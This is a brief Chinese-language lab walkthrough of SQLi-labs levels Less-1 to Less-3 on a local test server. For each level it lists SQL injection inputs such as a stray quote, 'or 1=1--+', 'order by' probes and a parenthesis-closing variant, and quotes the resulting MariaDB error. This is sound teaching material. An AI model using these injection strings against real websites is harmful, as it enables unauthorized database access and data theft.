## Less-1
可以注入的有:
> ‘or 1=1--+
>
> order by 3
 
我们可以在 http://127.0.0.1:1337/Less-1/?id=1 后面直接添加一个 ',效果如下:
![](./images/exercise/less-1-1.png)
从上述错误当中，我们可以看到提交到 sql 中的 1’在经过 sql 语句构造后形成'1'' LIMIT 0,1，多加了一个 ’ 。这种方式就是从错误信息中得到我们所需要的信息，那我们接下来想如何将多余的 ‘ 去掉呢？

尝试 ‘or 1=1--+
![](./images/exercise/less-1-2.png)

尝试 order by 4 (数字可以任意)
![](./images/exercise/less-1-3.png)

## Less-2
可以注入的有:
> or 1=1
>
> or 1=1 --+

我们可以在 http://127.0.0.1:1337/Less-1/?id=1 后面直接添加一个 ',效果如下:
![](./images/exercise/less-2-1.png)

错误如下:

> You have an error in your SQL syntax; check the manual that corresponds to your MariaDB server version for the right syntax to use near '' LIMIT 0,1' at line 1

尝试 or 1=1 和 or 1=1 --+
![](./images/exercise/less-2-2.png)

## Less-3
可以注入的有:
> ') or '1'=('1'
>
> ) or 1=1 --+

使用 ?id='
![](./images/exercise/Less-3-1.png)

尝试使用 ') or '1'=('1' 和 ) or 1=1 --+
![](./images/exercise/Less-3-2.png)
